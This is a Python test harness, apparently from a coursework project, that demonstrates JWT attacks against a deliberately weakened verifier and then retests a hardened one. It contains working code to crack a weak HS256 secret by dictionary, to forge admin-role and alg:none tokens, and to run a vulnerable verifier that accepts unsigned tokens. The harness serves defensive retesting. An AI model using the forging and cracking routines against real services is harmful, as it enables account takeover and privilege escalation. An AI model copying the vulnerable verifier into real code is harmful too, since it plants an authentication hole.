#!/usr/bin/env python3
"""
Isolated JWT attack / retest harness for Sahaj-Karya (jwt-security-hardening branch).

Mirrors the common jwt_tool workflows used in coursework demos:
  - decode / inspect
  - alg:none forgery
  - weak-secret dictionary crack (-C style)
  - privilege-escalation forgery after cracking

Does NOT talk to a live database. It exercises the same crypto rules that
jsonwebtoken enforces when algorithms are (or are not) pinned.

Evidence is written to backend/scripts/jwt_demo_evidence.json
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import sys
import time
from pathlib import Path

try:
    import jwt as pyjwt
except ImportError:
    print("Install PyJWT: pip install PyJWT", file=sys.stderr)
    sys.exit(1)

EVIDENCE_PATH = Path(__file__).resolve().parent / "jwt_demo_evidence.json"

# Deliberately weakened config (Phase A only)
WEAK_SECRET = "secret"
WORDLIST = ["password", "admin", "changeme", "secret", "jwt_secret", "sahaj"]

# Hardened secret (Phase B) — 48 random-looking bytes, not used in source for real deploys
STRONG_SECRET = "xK9mP2vL8qR4nT6wY1zA5bC7dE0fG3hJ6kM9nP2qS5tV8wX1yZ4aB7cD0eF"


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def b64url_json(obj: dict) -> str:
    return b64url(json.dumps(obj, separators=(",", ":")).encode("utf-8"))


def hs256_sign(msg: bytes, secret: str) -> str:
    digest = hmac.new(secret.encode("utf-8"), msg, hashlib.sha256).digest()
    return b64url(digest)


def craft_token(header: dict, payload: dict, secret: str | None) -> str:
    h = b64url_json(header)
    p = b64url_json(payload)
    signing_input = f"{h}.{p}".encode("ascii")
    if secret is None:
        # alg:none — empty signature segment
        return f"{h}.{p}."
    return f"{h}.{p}.{hs256_sign(signing_input, secret)}"


def crack_hs256(token: str, wordlist: list[str]) -> str | None:
    """Dictionary crack equivalent to jwt_tool -C -d wordlist.txt"""
    try:
        header_b64, payload_b64, sig_b64 = token.split(".")
    except ValueError:
        return None
    signing_input = f"{header_b64}.{payload_b64}".encode("ascii")
    for word in wordlist:
        candidate = hs256_sign(signing_input, word)
        if candidate == sig_b64:
            return word
    return None


def vulnerable_verify(token: str, secret: str):
    """
    Pre-fix posture: secret is a string, algorithm taken from the token header
    (jsonwebtoken without `algorithms` allow-list historically accepted any HMAC
    alg; we additionally illustrate alg:none acceptance for the demo).
    """
    header_b64, payload_b64, sig_b64 = token.split(".")
    header = json.loads(base64.urlsafe_b64decode(header_b64 + "=="))
    payload = json.loads(base64.urlsafe_b64decode(payload_b64 + "=="))
    alg = header.get("alg", "")

    if alg == "none" or alg == "None" or alg == "NONE":
        # Classic misconfiguration: trust unsigned tokens
        return payload

    if alg.startswith("HS"):
        expected = hs256_sign(f"{header_b64}.{payload_b64}".encode("ascii"), secret)
        if not hmac.compare_digest(expected, sig_b64):
            raise ValueError("signature mismatch")
        return payload

    raise ValueError(f"unsupported alg {alg}")


def hardened_verify(token: str, secret: str):
    """Post-fix: strict HS256 allow-list via PyJWT (mirrors jsonwebtoken algorithms:['HS256'])."""
    return pyjwt.decode(token, secret, algorithms=["HS256"])


def main() -> int:
    evidence: dict = {
        "branch": "jwt-security-hardening",
        "tooling": "PyJWT + custom jwt_tool-style crack/forge harness",
        "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "phases": {},
    }

    print("=" * 72)
    print("PHASE A — Deliberately weakened JWT config (exploit)")
    print("=" * 72)

    victim_payload = {
        "sub": "user-employee-001",
        "role": "employee",
        "employeeId": "emp-001",
        "sectorId": "sec-dev",
        "exp": int(time.time()) + 900,
    }
    legit = craft_token({"alg": "HS256", "typ": "JWT"}, victim_payload, WEAK_SECRET)
    print(f"[A1] Issued access token with weak secret '{WEAK_SECRET}':\n    {legit}\n")

    cracked = crack_hs256(legit, WORDLIST)
    print(f"[A2] Dictionary crack (jwt_tool -C style) -> secret = {cracked!r}")
    assert cracked == WEAK_SECRET

    forged_payload = {
        "sub": "user-attacker",
        "role": "admin",  # privilege escalation claim
        "employeeId": None,
        "sectorId": None,
        "exp": int(time.time()) + 900,
    }
    forged = craft_token({"alg": "HS256", "typ": "JWT"}, forged_payload, cracked)
    print(f"[A3] Forged privilege-escalation token:\n    {forged}\n")

    none_token = craft_token({"alg": "none", "typ": "JWT"}, forged_payload, None)
    print(f"[A4] alg:none forged token:\n    {none_token}\n")

    a_forged_ok = vulnerable_verify(forged, WEAK_SECRET)
    a_none_ok = vulnerable_verify(none_token, WEAK_SECRET)
    print(f"[A5] Vulnerable verifier accepted forged HS256 admin token: {a_forged_ok['role']}")
    print(f"[A6] Vulnerable verifier accepted alg:none admin token:     {a_none_ok['role']}")

    evidence["phases"]["A_vulnerable"] = {
        "weak_secret": WEAK_SECRET,
        "legit_token": legit,
        "cracked_secret": cracked,
        "forged_admin_token": forged,
        "alg_none_token": none_token,
        "vulnerable_accepts_forged": True,
        "vulnerable_accepts_alg_none": True,
        "accepted_role": a_forged_ok["role"],
    }

    print()
    print("=" * 72)
    print("PHASE B — Hardened config (strict algorithms + strong secret)")
    print("=" * 72)

    strong_legit = craft_token({"alg": "HS256", "typ": "JWT"}, victim_payload, STRONG_SECRET)
    print(f"[B1] Legit token with strong secret verifies: ", end="")
    print(hardened_verify(strong_legit, STRONG_SECRET)["role"])

    results = {}
    for label, token in [
        ("forged_with_weak_secret", forged),
        ("alg_none", none_token),
        ("alg_confusion_rs256_header", craft_token({"alg": "RS256", "typ": "JWT"}, forged_payload, WEAK_SECRET)),
    ]:
        try:
            hardened_verify(token, STRONG_SECRET)
            results[label] = "ACCEPTED (FAIL)"
        except Exception as exc:
            results[label] = f"REJECTED ({type(exc).__name__}: {exc})"
        print(f"[B2] {label}: {results[label]}")

    # Confirm crack fails against strong secret
    crack_strong = crack_hs256(strong_legit, WORDLIST)
    print(f"[B3] Dictionary crack against strong secret: {crack_strong!r} (expected None)")

    evidence["phases"]["B_hardened"] = {
        "algorithm_allow_list": ["HS256"],
        "strong_secret_length_bytes": len(STRONG_SECRET.encode("utf-8")),
        "legit_verifies": True,
        "rejection_results": results,
        "dictionary_crack_result": crack_strong,
        "all_attacks_rejected": all(v.startswith("REJECTED") for v in results.values()) and crack_strong is None,
    }

    EVIDENCE_PATH.write_text(json.dumps(evidence, indent=2), encoding="utf-8")
    print()
    print(f"Evidence written to {EVIDENCE_PATH}")
    print("PASS" if evidence["phases"]["B_hardened"]["all_attacks_rejected"] else "FAIL")
    return 0 if evidence["phases"]["B_hardened"]["all_attacks_rejected"] else 1


if __name__ == "__main__":
    raise SystemExit(main())
